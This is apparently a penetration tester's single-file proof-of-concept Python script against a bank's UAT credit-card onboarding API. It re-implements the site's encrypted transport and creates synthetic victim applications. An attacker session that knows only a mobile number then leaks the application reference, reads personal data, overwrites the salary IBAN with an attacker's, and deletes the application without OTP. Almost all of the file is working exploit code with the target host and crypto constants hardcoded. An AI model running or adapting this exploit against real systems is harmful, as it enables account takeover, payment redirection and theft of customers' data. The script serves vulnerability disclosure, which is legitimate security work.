#!/usr/bin/env python3
"""
PTM-49 / ADCB-1689 — F-11 (Critical) full automated PoC — SINGLE FILE, self-contained
=====================================================================================

What it does
------------
PHASE 1 (Victim setup):
  Creates two credit-card applications on the UAT Unified Onboarding API:
    * Victim #1: in-progress at the employment-eligibility / offer stage (isIbanRequired="Y")
    * Victim #2: fully submitted (IBAN + address + review/T&C swipe -> isApplicationSubmitted="Y")
  Uses the UAT test EID 784198858369209 (unlocks EFR mock) and generates EIDA images locally.

PHASE 2 (Attacker — new session, knows ONLY the victim's mobile number):
  1. sub-contact-details-cc with victim mobile + attacker email  -> session is bound to the
     victim's application and the response leaks data.appRefNo (no OTP verified)
  2. inq-retry-cc stage L -> reads victim PII (email, mobile, employer, income, DOJ, card name,
     and salary IBAN for the submitted victim)
  3. inq-retry-cc stage E -> eligibility (isEligible, isIbanRequired, min/max amounts)
  4. inq-retry-cc stage F -> isApplicationSubmitted
  5. submit-salary-iban with attacker IBAN + empty ID fields -> overwrites salary IBAN (no OTP)
  6. cc_dropoff -> marks the application dropped off (no OTP)
  7. discard-cc-application -> deletes the application (no OTP; works on submitted apps too)
  8. Victim's own session is then locked out (HTTP 403)

Every step prints its request payload and full decrypted response, and the complete transcript
is saved to scripts/recon/f11_full_poc_transcript.json.

Usage
-----
  .venv/bin/python scripts/f11_full_poc.py                  # both victims (default)
  .venv/bin/python scripts/f11_full_poc.py --victims inprogress
  .venv/bin/python scripts/f11_full_poc.py --victims submitted
  .venv/bin/python scripts/f11_full_poc.py --no-destroy     # skip dropoff/discard

Requirements: Python 3, requests, cryptography, Pillow (all present in the project .venv).
Tested against UAT only (synthetic data, fixed UAT OTP 111111, test EID 784198858369209).
"""
import argparse
import base64
import hashlib
import io
import json
import os
import random
import re
import secrets
import sys
import time
import uuid

import requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

# ============================================================================
#  CONFIG / CONSTANTS
# ============================================================================
SITE = "https://privatebankingonboardinguat.adcb.com"
BASE = SITE + "/unifiedonboarding-be"

ENC_SALT = "3FF2EC019C627B945225DEBAD71A01B6985FE84C95A70EB132882F88C0A59A44"
ORIG_IV = "F27D5C9927726BCEFE7510B1BDD3D126"
REG_P = int(
    "992C0121D709541C5AC7A5314928A29EAF83379FA173855797656F7E8D619ABF4E78B674A9124EBCB3EFA03C06794A756B64D466DC0BE599B6072031F979E8CD2201860AA628338484A63B11E12264AD3DF8202C44C238B895A0F5BBEE4A877B3812628E3E5B088AB827B7D5F1A16EF0292E9A539DE2153F97CB50EA364659CF",
    16,
)
SRP_N = int(
    "67023974718585348279895058792978999237671946155900853150421207619504873984279879743086720171651385477085462359692627418829874042895872317850584447392346203595033284363473295191819842794703178813665259187563807365820304038063562221166705855009787750514191624821367415799540987140489321799001611323806258702385"
)
TEST_EID = "784198858369209"
OTP = "111111"
VICTIM_IBAN = "AE780031234567890123456"    # ADCB (used for submitted victim)
ATTACKER_IBAN = "AE850261234567890123456"  # ENBD (attacker overwrite)

HERE = os.path.dirname(os.path.abspath(__file__))
TRANSCRIPT_PATH = os.path.join(HERE, "recon", "f11_full_poc_transcript.json")

LOG = []  # every step: {phase, label, endpoint, request, http, response}


# ============================================================================
#  TRANSPORT CRYPTO + API CLIENT (re-implementation of the site's envelope)
# ============================================================================
def sha512_hex(s: str) -> str:
    return hashlib.sha512(s.encode("utf-8")).hexdigest().upper()


def _pad_hex(h: str) -> str:
    return "0" + h if len(h) % 2 else h


def _aes_key(auth_key: str, salt_hex: str) -> bytes:
    salt = bytes.fromhex(_pad_hex(salt_hex))
    return hashlib.pbkdf2_hmac("sha512", auth_key.encode("utf-8"), salt, 1, dklen=32)


def jse_encrypt(auth_key: str, salt_hex: str, iv: str, plaintext: str) -> str:
    key = _aes_key(auth_key, salt_hex)
    ct = AESGCM(key).encrypt(iv.encode("utf-8"), plaintext.encode("utf-8"), None)
    return base64.b64encode(ct).decode()


def jse_decrypt(auth_key: str, salt_hex: str, iv: str, b64: str) -> str:
    key = _aes_key(auth_key, salt_hex)
    return AESGCM(key).decrypt(iv.encode("utf-8"), base64.b64decode(b64), None).decode("utf-8")


def client_handshake():
    """Return (b, r) where b = 5^r mod P (mirrors the front-end BigInteger logic)."""
    rand_hex = os.urandom(64).hex()
    k_hex = sha512_hex(rand_hex).upper()
    reg_rand = 0
    for ch in k_hex:
        reg_rand = reg_rand * 10 + int(ch, 16)
    if reg_rand >= SRP_N:
        reg_rand = reg_rand % (SRP_N - 1)
    if reg_rand < 2:
        reg_rand = 2
    r = int(sha512_hex(str(reg_rand)), 16)
    return pow(5, r, REG_P), r


class UOJClient:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers.update({
            "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "Accept": "application/json",
            "Referer": SITE + "/unifiedonboarding/cards/card-type/?ntc=true",
        })
        self.enc_key = None
        self.static_token = None

    def _post(self, url, data, auth_step, module, path, extra_headers=None):
        if auth_step == "pre":
            key = sha512_hex("UOJ" + path)
            salt = ENC_SALT
            iv = sha512_hex(ORIG_IV + path)
        else:
            key = self.enc_key
            salt = sha512_hex(self.enc_key + path)
            iv = sha512_hex(ORIG_IV + path + self.enc_key)
        body = {"data": jse_encrypt(key, salt, iv, json.dumps(data, separators=(",", ":")))}
        r = self.s.post(url, json=body, headers=extra_headers or {})
        try:
            j = r.json()
        except Exception:
            return r, None
        if isinstance(j, dict) and "data" in j and isinstance(j["data"], str):
            try:
                return r, json.loads(jse_decrypt(key, salt, iv, j["data"]))
            except Exception as e:
                return r, {"_decrypt_error": str(e), "_raw": j}
        return r, j


def new_session() -> UOJClient:
    """Full public bootstrap: session init, SRP-style handshake, cc sub-handshake, auth token."""
    c = UOJClient()
    c.s.get(SITE + "/unifiedonboarding/get-started/")
    html = c.s.get(SITE + "/unifiedonboarding/cards/card-type/?ntc=true").text
    c.static_token = re.search(r'staticToken\\?":\\?"([^"\\]+)', html).group(1)
    c.s.post(SITE + "/unifiedonboarding/api/session/")
    b, rr = client_handshake()
    _, j = c._post(BASE + "/generic/api/v1/handshake/inq-handshake", {"b": str(b)}, "pre", "generic", "handshake/inq-handshake")
    c.enc_key = str(pow(int(j["a"]), rr, REG_P))
    ip = c.s.get(SITE + "/unifiedonboarding/api/client-ip").json().get("ip")
    dev = {
        "deviceId": f"BROWSER-{str(uuid.uuid4()).upper()}-{int(time.time() * 1000)}",
        "deviceIp": ip,
        "deviceInfo": "Mac_macOS1015|MacIntel",
        "clientId": secrets.token_hex(5).upper()[:9],
        "token": c.static_token,
    }
    _, j2 = c._post(BASE + "/cc/api/v1/handshake/sub-handshake", dev, "post", "cc", "handshake/sub-handshake",
                    {"apitoken": c.static_token})
    tok = j2["data"]["accessToken"]
    c.s.headers["Authorization"] = tok
    c.s.cookies.set("apiToken", tok, domain="privatebankingonboardinguat.adcb.com", path="/")
    return c


# ============================================================================
#  LOGGING / PRETTY OUTPUT
# ============================================================================
SECRET_FIELDS = ("frontSideBase64", "backSideBase64", "signatureBase64")
STEP_NO = [0]


def step(title, phase):
    STEP_NO[0] += 1
    print("\n" + "=" * 100)
    print(f"STEP {STEP_NO[0]:02d} [{phase}] — {title}")
    print("=" * 100)


def api(c, phase, label, path, payload, redact=()):
    """POST an encrypted request, print request/response, append to transcript."""
    r, j = c._post(BASE + "/cc/api/v1/" + path, payload, "post", "cc", path)
    http = r.status_code
    shown = {k: (f"<base64 {len(v)} chars>" if (k in redact and isinstance(v, str)) else v)
             for k, v in payload.items()}
    print(f"  POST {BASE}/cc/api/v1/{path}")
    print("  Request :", json.dumps(shown, ensure_ascii=False))
    if isinstance(j, dict):
        rc, ec = j.get("returnCode"), j.get("errorCode")
        m = j.get("message")
        msg = (m.get("message_en") if isinstance(m, dict) else m) or ""
        print(f"  Response: HTTP {http} | returnCode={rc!r} errorCode={ec!r} message={msg!r}")
        print("  Body    :", json.dumps(j, ensure_ascii=False))
    else:
        print(f"  Response: HTTP {http} | raw body: {r.text[:300]!r}")
    LOG.append({"phase": phase, "label": label, "endpoint": "/cc/api/v1/" + path,
                "request": shown, "http": http, "response": j if j is not None else r.text[:300]})
    return r, j


# ============================================================================
#  EIDA IMAGES (generated locally; the UAT EIDA step accepts these)
# ============================================================================
def _font(size):
    from PIL import ImageFont
    for p in ["/System/Library/Fonts/Supplemental/Arial.ttf", "/System/Library/Fonts/Helvetica.ttc"]:
        try:
            return ImageFont.truetype(p, size)
        except Exception:
            pass
    return ImageFont.load_default()


def generate_eida_images(eid: str):
    """Return (front_b64, back_b64, signature_b64) as base64 PNG strings."""
    from PIL import Image, ImageDraw
    f = _font

    # ---- front ----
    img = Image.new("RGB", (1010, 636), (235, 240, 245))
    d = ImageDraw.Draw(img)
    d.rectangle([0, 0, 1010, 110], fill=(15, 60, 110))
    d.text((40, 30), "UNITED ARAB EMIRATES", fill=(255, 255, 255), font=f(34))
    d.text((40, 72), "RESIDENT IDENTITY CARD", fill=(230, 230, 230), font=f(24))
    d.text((40, 130), "ID Number", fill=(90, 90, 90), font=f(18)); d.text((220, 126), eid, fill=(10, 10, 10), font=f(30))
    d.text((40, 190), "Name", fill=(90, 90, 90), font=f(18)); d.text((220, 186), "TEST CUSTOMER", fill=(10, 10, 10), font=f(28))
    d.text((40, 250), "Nationality", fill=(90, 90, 90), font=f(18)); d.text((220, 246), "UNITED ARAB EMIRATES", fill=(10, 10, 10), font=f(24))
    d.text((40, 300), "Date of Birth", fill=(90, 90, 90), font=f(18)); d.text((220, 296), "01/01/1988", fill=(10, 10, 10), font=f(24))
    d.text((40, 350), "Sex", fill=(90, 90, 90), font=f(18)); d.text((220, 346), "M", fill=(10, 10, 10), font=f(24))
    d.text((40, 400), "Issuing Date", fill=(90, 90, 90), font=f(18)); d.text((220, 396), "01/01/2024", fill=(10, 10, 10), font=f(24))
    d.text((520, 300), "Expiry Date", fill=(90, 90, 90), font=f(18)); d.text((520, 340), "01/01/2030", fill=(10, 10, 10), font=f(26))
    d.rectangle([760, 420, 960, 560], fill=(200, 210, 220)); d.text((800, 470), "PHOTO", fill=(120, 120, 120), font=f(20))
    mrz1 = ("IDARE" + eid + "<<<<<<<<<<<<<<<<<<").ljust(30, "<")[:30]
    mrz2 = "9001010M3001016ARE<<<<<<<<<<<<<<<0"[:30]
    mrz3 = ("TEST<<CUSTOMER" + "<<<<<<<<<<<<<<<<<<<<<<<<").ljust(30, "<")[:30]
    d.rectangle([0, 540, 1010, 636], fill=(245, 245, 245))
    d.text((20, 548), mrz1, fill=(0, 0, 0), font=f(22)); d.text((20, 578), mrz2, fill=(0, 0, 0), font=f(22)); d.text((20, 608), mrz3, fill=(0, 0, 0), font=f(22))
    front = _b64_png(img)

    # ---- back ----
    img = Image.new("RGB", (1010, 636), (240, 242, 245)); d = ImageDraw.Draw(img)
    d.rectangle([0, 0, 1010, 80], fill=(15, 60, 110))
    d.text((40, 22), "UNITED ARAB EMIRATES - RESIDENT IDENTITY CARD (BACK)", fill=(255, 255, 255), font=f(26))
    d.text((40, 120), "ID Number: " + eid, fill=(10, 10, 10), font=f(26))
    for i in range(10):
        d.text((40, 190 + i * 36), "Machine readable zone and issuing authority details line %d" % i, fill=(60, 60, 60), font=f(18))
    for x in range(60, 960, 18):
        d.rectangle([x, 540, x + random.choice([4, 8, 12]), 620], fill=(0, 0, 0))
    back = _b64_png(img)

    # ---- signature ----
    img = Image.new("RGB", (400, 140), (255, 255, 255)); d = ImageDraw.Draw(img)
    pts = [(20, 90), (60, 40), (90, 100), (130, 50), (160, 95), (200, 60), (240, 100), (280, 45), (320, 95), (370, 70)]
    d.line(pts, fill=(10, 10, 50), width=4)
    sig = _b64_png(img)
    return front, back, sig


def _b64_png(img):
    buf = io.BytesIO(); img.save(buf, format="PNG")
    return base64.b64encode(buf.getvalue()).decode()


# ============================================================================
#  PHASE 1 — VICTIM CREATION
# ============================================================================
def contact_payload(mobile, email, now):
    return {
        "mobileNo": mobile, "email": email, "agentCode": "",
        "creditVerifyConsent": now, "privacyPolicy": now, "adcbStatementConsent": now,
        "journeyType": "CC", "productType": "CC", "bankingType": "C",
        "productCode": "356", "promoCode": "", "partnerRefNum": "", "kfsConsent": now,
    }


def create_victim(label, submitted):
    """Create a victim application. Returns dict with app/mobile/email/session/etc."""
    print("\n" + "#" * 100)
    print(f"#  PHASE 1 — CREATING VICTIM ({label}"
          + (" — will be fully submitted)" if submitted else " — in-progress at eligibility/offer stage)"))
    print("#" * 100)
    phase = f"VICTIM:{label}"
    now = time.strftime("%d/%m/%Y %H:%M:%S")
    mobile = f"97150{random.randint(1000000, 9999999)}"
    email = f"victim.{label}.{secrets.token_hex(3)}@example.com"
    front, back, sig = generate_eida_images(TEST_EID)

    c = new_session()
    step(f"Victim({label}): create contact details (mobile={mobile}, email={email})", phase)
    _, j = api(c, phase, "contact", "sub-contact-details-cc", contact_payload(mobile, email, now))
    assert isinstance(j, dict) and j.get("returnCode") == "0", f"contact failed: {j}"
    app = j["data"]["appRefNo"]; otp_ref = j["data"]["otpRefNumber"]
    print(f"  >> Victim appRefNo = {app}")

    step(f"Victim({label}): verify MOBILE OTP", phase)
    _, jm = api(c, phase, "mobile OTP verify", "auth/send-verify-otp",
                {"appRefNo": app, "otpChannelType": "M", "action": "VERIFY", "otp": OTP,
                 "otpRefNumber": otp_ref, "partnerJourney": ""})
    assert isinstance(jm, dict) and jm.get("returnCode") == "0", f"mobile OTP failed: {jm}"
    email_ref = (jm.get("data") or {}).get("otpRefNumber")

    step(f"Victim({label}): verify EMAIL OTP", phase)
    _, je = api(c, phase, "email OTP verify", "auth/send-verify-otp",
                {"appRefNo": app, "otpChannelType": "E", "action": "VERIFY", "otp": OTP, "otpRefNumber": email_ref})
    assert isinstance(je, dict) and je.get("returnCode") == "0", f"email OTP failed: {je}"

    step(f"Victim({label}): salary details (25000 income / 5000 expenses)", phase)
    _, js = api(c, phase, "salary", "sub-salary-details-cc",
                {"employmentStatus": "Salaried", "monthlyIncome": 25000, "estimatedMonthlyExpenses": 5000, "appRefNo": app})
    assert isinstance(js, dict) and js.get("returnCode") == "0", f"salary failed: {js}"

    step(f"Victim({label}): EIDA with test EID {TEST_EID} (generated images)", phase)
    eida = {
        "appRefNo": app, "eidaFullName": "TEST CUSTOMER", "eidaNationality": "UNITED ARAB EMIRATES",
        "eidaGender": "M", "eidaNumber": TEST_EID, "eidaDob": "01/01/1988",
        "eidaIssueDate": "01/01/2024", "eidaExpiryDate": "01/01/2030",
        "backSideBase64": back, "frontSideBase64": front, "signatureBase64": sig,
        "signatureExtension": "png", "eidaConsent": now, "eidaExtension": "png",
        "eidaMrzString": "SURBRSsNzg0MTk5ODg1ODM2OTIwOQ==", "eidaCaptureType": "EUSI",
    }
    _, jeida = api(c, phase, "eida", "sub-eida-details-cc", eida, redact=SECRET_FIELDS)
    assert isinstance(jeida, dict) and jeida.get("returnCode") == "0", f"eida failed: {jeida}"

    step(f"Victim({label}): mock EFR face verification (test EID)", phase)
    _, jefr = api(c, phase, "mock EFR", "efr/mock-verify-face-print", {"appRefNo": app, "eida": TEST_EID, "isETB": "N"})
    assert isinstance(jefr, dict) and jefr.get("returnCode") == "0", f"mock EFR failed: {jefr}"

    step(f"Victim({label}): submit EFR result to Orkes", phase)
    _, jork = api(c, phase, "orkes", "efr/submit-efr-to-orkes", {"appRefNo": app})
    assert isinstance(jork, dict) and jork.get("returnCode") == "0", f"orkes failed: {jork}"

    step(f"Victim({label}): employment details -> eligibility", phase)
    _, jemp = api(c, phase, "employment", "sub-employment-details-cc",
                  {"employerCode": "054000", "employerName": "EMIRATES AIRLINES", "otherCompanyName": "",
                   "dateOfJoining": "01/2020", "appRefNo": app, "updateEmpDetails": "Y"})
    elig = (jemp or {}).get("data") or {}
    assert jemp.get("returnCode") == "0" and elig.get("isEligible") == "Y" and elig.get("isIbanRequired") == "Y", f"employment failed: {jemp}"
    short = elig.get("shortName", "SIVARAO")
    print(f"  >> Eligibility: isEligible={elig.get('isEligible')} isIbanRequired={elig.get('isIbanRequired')} "
          f"isHrcpvRequired={elig.get('isHrcpvRequired')} min={elig.get('minEligibilityAmount')} max={elig.get('maxEligibilityAmount')} shortName={short}")

    victim = {"label": label, "app": app, "mobile": mobile, "email": email, "session": c,
              "short": short, "submitted": submitted, "elig": elig, "workflowId": None}

    if submitted:
        step(f"Victim({label}): verify IBAN {VICTIM_IBAN}", phase)
        _, jv = api(c, phase, "verify-iban", "verify-iban", {"iban": VICTIM_IBAN, "appRefNo": app})
        assert jv.get("returnCode") == "0", f"verify-iban failed: {jv}"

        step(f"Victim({label}): submit salary IBAN {VICTIM_IBAN}", phase)
        _, ji = api(c, phase, "submit-salary-iban", "submit-salary-iban",
                    {"appRefNo": app, "ibanSalaryAccount": VICTIM_IBAN, "ibanIdentificationType": "", "ibanIdNumber": ""})
        assert ji.get("returnCode") == "0", f"submit-salary-iban failed: {ji}"

        step(f"Victim({label}): delivery address", phase)
        addr = {
            "appRefNo": app, "resiBuildingName": "PTM TOWER", "resiBuildingNumber": "101",
            "resiStreetName": "TEST STREET", "resiArea": "AL DANAH", "resiCity": "ABU DHABI",
            "resiCountry": "United Arab Emirates", "isDeliveryAddressSame": "N", "addressType": "D",
            "nameOnCard": short, "requestedAmount": "125000.0", "deliveryPreferenceType": "SELF",
            "receiverName": "", "receiverPhoneNumber": "", "poBoxNumber": "", "poBoxEmirate": "",
            "customerAddressConfirmationConsent": "", "deliverToThirdPartyConsent": "",
        }
        _, ja = api(c, phase, "address", "sub_address_details", addr)
        assert ja.get("returnCode") == "0", f"address failed: {ja}"

        step(f"Victim({label}): review T&C swipe -> sub_cust_pref_cc (submits application)", phase)
        now2 = time.strftime("%d/%m/%Y %H:%M:%S")
        _, jp = api(c, phase, "sub_cust_pref_cc", "sub_cust_pref_cc",
                    {"appRefNo": app, "murabahaConsent": "", "statementDate": "5", "productCode": "356",
                     "kfsConsent": now2, "scheduleOfFeesConsent": now2, "nameOnCard": short, "bankingType": "C"})
        assert jp.get("returnCode") == "0", f"sub_cust_pref_cc failed: {jp}"
        victim["workflowId"] = (jp.get("data") or {}).get("workflowId")
        print(f"  >> Submitted. workflowId = {victim['workflowId']}")

    print(f"\n  [victim {label} READY] appRefNo={app} mobile={mobile} email={email} submitted={submitted}")
    return victim


# ============================================================================
#  PHASE 2 — ATTACKER (fresh session, knows ONLY the victim's mobile number)
# ============================================================================
def attack(victim, do_destroy=True):
    label = victim["label"]
    app = victim["app"]; mobile = victim["mobile"]
    phase = f"ATTACKER:{label}"
    attacker_email = f"attacker.poc.{secrets.token_hex(3)}@example.com"
    summary = {"label": label, "victim_app": app, "victim_mobile": mobile, "victim_email": victim["email"],
               "attacker_email": attacker_email}

    print("\n" + "#" * 100)
    print(f"#  PHASE 2 — ATTACKER against victim '{label}'  (appRefNo={app}, mobile={mobile})")
    print(f"#  Attacker starts a BRAND-NEW session and knows ONLY the victim's mobile number.")
    print(f"#  Attacker does NOT know the victim's email, OTP, appRefNo or session cookies.")
    print("#" * 100)

    att = new_session()
    print(f"\n  Attacker fresh session created. Attacker email chosen: {attacker_email}")

    # ---- 1. Contact with victim mobile: binds session + leaks appRefNo ----
    step("ATTACKER: submit contact details with victim's mobile + attacker's email (NO OTP)", phase)
    now = time.strftime("%d/%m/%Y %H:%M:%S")
    _, jc = api(att, phase, "attacker contact", "sub-contact-details-cc",
                contact_payload(mobile, attacker_email, now))
    leaked_app = (jc.get("data") or {}).get("appRefNo") if isinstance(jc, dict) else None
    print(f"  >> Victim appRefNo leaked in response data: {leaked_app!r}")
    print(f"  >> Matches victim's application: {leaked_app == app} (victim app = {app})")
    print(f"  >> returnCode was {jc.get('returnCode')!r}"
          + ("  (generic error response, yet data.appRefNo is still returned and the session is bound)"
             if jc.get("returnCode") != "0" else "  (success response; frontend proceeds to OTP screen)")
          + f"; otpRefNumber = {(jc.get('data') or {}).get('otpRefNumber')!r} (NOT used/verified)")
    assert leaked_app == app, f"expected victim appRefNo {app}, got {leaked_app}"
    summary["session_bound_appRefNo"] = leaked_app

    # ---- 2. PII read: inq-retry-cc stages L / E / F (NO OTP) ----
    step("ATTACKER: inq-retry-cc stage L — read victim PII (no OTP verified)", phase)
    _, jl = api(att, phase, "inq-retry-cc L", "inq-retry-cc", {"appRefNo": app, "stage": "L"})
    l = (jl or {}).get("data") or {}
    pii = {k: l.get(k) for k in ("custEmailId", "custMobileNumber", "employerName", "custMonthlyIncome",
                                 "dateOfJoining", "cardEmbossName", "customerType", "isETB", "iban")}
    print("  >> PII disclosed to attacker:", json.dumps(pii, ensure_ascii=False))
    assert l.get("custEmailId") == victim["email"], f"PII email mismatch: {l.get('custEmailId')}"
    assert l.get("employerName") == "EMIRATES AIRLINES"
    summary["pii_disclosed"] = pii

    step("ATTACKER: inq-retry-cc stage E — eligibility data", phase)
    _, je2 = api(att, phase, "inq-retry-cc E", "inq-retry-cc", {"appRefNo": app, "stage": "E"})
    e = (je2 or {}).get("data") or {}
    print("  >> Eligibility disclosed:", json.dumps({k: e.get(k) for k in (
        "isEligible", "isIbanRequired", "isHrcpvRequired", "minEligibilityAmount", "maxEligibilityAmount")}, ensure_ascii=False))
    summary["eligibility_disclosed"] = {k: e.get(k) for k in ("isEligible", "isIbanRequired", "minEligibilityAmount", "maxEligibilityAmount")}

    step("ATTACKER: inq-retry-cc stage F — application / submission status", phase)
    _, jf = api(att, phase, "inq-retry-cc F", "inq-retry-cc", {"appRefNo": app, "stage": "F"})
    f = (jf or {}).get("data") or {}
    print(f"  >> isApplicationSubmitted = {f.get('isApplicationSubmitted')!r}, applicationStatus = {f.get('applicationStatus')!r}")
    summary["isApplicationSubmitted"] = f.get("isApplicationSubmitted")
    assert f.get("isApplicationSubmitted") == ("Y" if victim["submitted"] else "N")

    # ---- 3. Overwrite salary IBAN with attacker IBAN (NO OTP) ----
    step(f"ATTACKER: overwrite salary IBAN with attacker IBAN {ATTACKER_IBAN} (no OTP)", phase)
    _, jiban = api(att, phase, "submit-salary-iban overwrite", "submit-salary-iban",
                   {"appRefNo": app, "ibanSalaryAccount": ATTACKER_IBAN, "ibanIdentificationType": "", "ibanIdNumber": ""})
    print("  >> IBAN write accepted:", jiban.get("returnCode") == "0")
    summary["iban_overwrite_rc"] = jiban.get("returnCode")
    assert jiban.get("returnCode") == "0"

    if do_destroy:
        # ---- 4. Drop-off ----
        step("ATTACKER: cc_dropoff on victim application (no OTP)", phase)
        _, jdo = api(att, phase, "cc_dropoff", "cc_dropoff", {"appRefNo": app, "dropOffReason": "F-11 PoC attacker"})
        print("  >> Drop-off accepted:", jdo.get("returnCode") == "0")
        summary["dropoff_rc"] = jdo.get("returnCode")
        assert jdo.get("returnCode") == "0"

        # ---- 5. Discard (delete) the application ----
        step("ATTACKER: discard-cc-application — delete victim application (no OTP)", phase)
        _, jdi = api(att, phase, "discard-cc-application", "discard-cc-application", {"appRefNo": app})
        print("  >> Discard accepted:", jdi.get("returnCode") == "0")
        summary["discard_rc"] = jdi.get("returnCode")
        assert jdi.get("returnCode") == "0"

        # ---- 6. Victim's own session is now locked out ----
        step("VICTIM session tries to access its own application after attacker discard", phase)
        r_after, j_after = api(victim["session"], phase, "victim session inq-retry-cc after discard",
                               "inq-retry-cc", {"appRefNo": app, "stage": "L"})
        print(f"  >> Victim's own session now receives HTTP {r_after.status_code}")
        summary["victim_session_http_after_discard"] = r_after.status_code
        assert r_after.status_code == 403
    else:
        print("\n  (--no-destroy: skipped dropoff / discard / lockout check)")

    print(f"\n  [ATTACKER against '{label}' COMPLETE]")
    return summary


# ============================================================================
#  MAIN
# ============================================================================
def main():
    ap = argparse.ArgumentParser(description="F-11 single-file PoC (victim creation + attacker takeover)")
    ap.add_argument("--victims", choices=["both", "inprogress", "submitted"], default="both",
                    help="which victim application(s) to create & attack (default: both)")
    ap.add_argument("--no-destroy", action="store_true", help="skip cc_dropoff / discard-cc-application / lockout check")
    args = ap.parse_args()

    print("=" * 100)
    print(" PTM-49 / ADCB-1689 — F-11 (Critical) single-file PoC")
    print(" Target :", SITE + "/unifiedonboarding/")
    print(" Test EID:", TEST_EID, "| UAT fixed OTP:", OTP, "| Attacker overwrite IBAN:", ATTACKER_IBAN, "| Victim IBAN:", VICTIM_IBAN)
    print(" Mode   : victims =", args.victims, "| destroy =", (not args.no_destroy))
    print("=" * 100)

    t0 = time.time()
    victims = []
    if args.victims in ("both", "inprogress"):
        victims.append(create_victim("inprogress", submitted=False))
    if args.victims in ("both", "submitted"):
        victims.append(create_victim("submitted", submitted=True))

    summaries = []
    for v in victims:
        summaries.append(attack(v, do_destroy=not args.no_destroy))

    # ---- Final summary ----
    print("\n" + "=" * 100)
    print(" FINAL SUMMARY — F-11 CONFIRMED")
    print("=" * 100)
    for s in summaries:
        pii = s.get("pii_disclosed") or {}
        print(f"\nVictim '{s['label']}':")
        print(f"  victim mobile (the ONLY input the attacker needs) : {s['victim_mobile']}")
        print(f"  victim appRefNo (leaked by contact response)      : {s['session_bound_appRefNo']}  (expected {s['victim_app']})")
        print(f"  attacker session bound WITHOUT OTP                : YES")
        print(f"  PII read via inq-retry-cc L                      : email={pii.get('custEmailId')} | mobile={pii.get('custMobileNumber')}")
        print(f"                                                      employer={pii.get('employerName')} | income={pii.get('custMonthlyIncome')} | DOJ={pii.get('dateOfJoining')} | cardName={pii.get('cardEmbossName')}")
        print(f"                                                      salary IBAN={pii.get('iban')}")
        elig = s.get("eligibility_disclosed") or {}
        print(f"  eligibility disclosed                            : isEligible={elig.get('isEligible')} isIbanRequired={elig.get('isIbanRequired')} min={elig.get('minEligibilityAmount')} max={elig.get('maxEligibilityAmount')}")
        print(f"  isApplicationSubmitted                           : {s.get('isApplicationSubmitted')}")
        print(f"  attacker IBAN overwrite returnCode               : {s.get('iban_overwrite_rc')}")
        if not args.no_destroy:
            print(f"  attacker drop-off returnCode                     : {s.get('dropoff_rc')}")
            print(f"  attacker discard-cc-application returnCode       : {s.get('discard_rc')}")
            print(f"  victim's own session after discard               : HTTP {s.get('victim_session_http_after_discard')} (locked out)")
    print(f"\nTotal elapsed: {time.time() - t0:.1f}s | steps logged: {len(LOG)}")
    print("=" * 100)
    print(" RESULT: F-11 CONFIRMED — an unauthenticated party knowing only the victim's mobile number")
    print(" bound to the victim application, read PII, overwrote salary IBAN, dropped off and discarded it.")
    print("=" * 100)

    os.makedirs(os.path.dirname(TRANSCRIPT_PATH), exist_ok=True)
    out = {
        "title": "F-11 single-file PoC transcript",
        "generated_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "target": SITE,
        "victims": [{k: v for k, v in v.items() if k != "session"} for v in victims],
        "summaries": summaries,
        "steps": LOG,
    }
    with open(TRANSCRIPT_PATH, "w") as f:
        json.dump(out, f, indent=1, ensure_ascii=False, default=str)
    print(f"\nTranscript saved to: {TRANSCRIPT_PATH}")


if __name__ == "__main__":
    main()
